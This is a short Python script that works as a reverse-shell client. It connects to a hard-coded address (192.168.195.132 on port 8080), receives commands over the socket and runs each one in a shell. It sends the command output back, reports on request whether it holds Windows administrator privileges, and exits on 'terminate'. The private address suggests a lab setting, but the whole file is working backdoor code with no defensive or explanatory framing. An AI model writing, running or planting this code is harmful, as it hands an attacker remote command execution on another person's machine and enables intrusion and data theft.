import socket
import subprocess
import ctypes


def check_admin():
    """Check if running as admin"""
    try:
        if ctypes.windll.shell32.IsUserAnAdmin():
            return "[+] Running with ADMINISTRATOR privileges!"
        else:
            return "[-] Running with USER level privileges"
    except:
        return "[-] Could not determine privilege level"


def connect():
    Mysocket = socket.socket()
    Mysocket.connect(("192.168.195.132", 8080))
    print("Connected to server")

    while True:
        command_data = Mysocket.recv(1024)
        command = command_data.decode().strip()


        print(f"Received command: '{command}'")

        if "terminate" in command:
            Mysocket.close()
            break


        elif command.lower() == "checkuserlevel":
            print("Running admin check...")
            result = check_admin()
            Mysocket.send(result.encode())

        else:
            CMD = subprocess.Popen(command, shell=True,
                                   stdout=subprocess.PIPE,
                                   stderr=subprocess.PIPE)
            stdout = CMD.stdout.read()
            stderr = CMD.stderr.read()
            Mysocket.send(stdout + stderr)


def main():
    connect()


if __name__ == "__main__":
    main()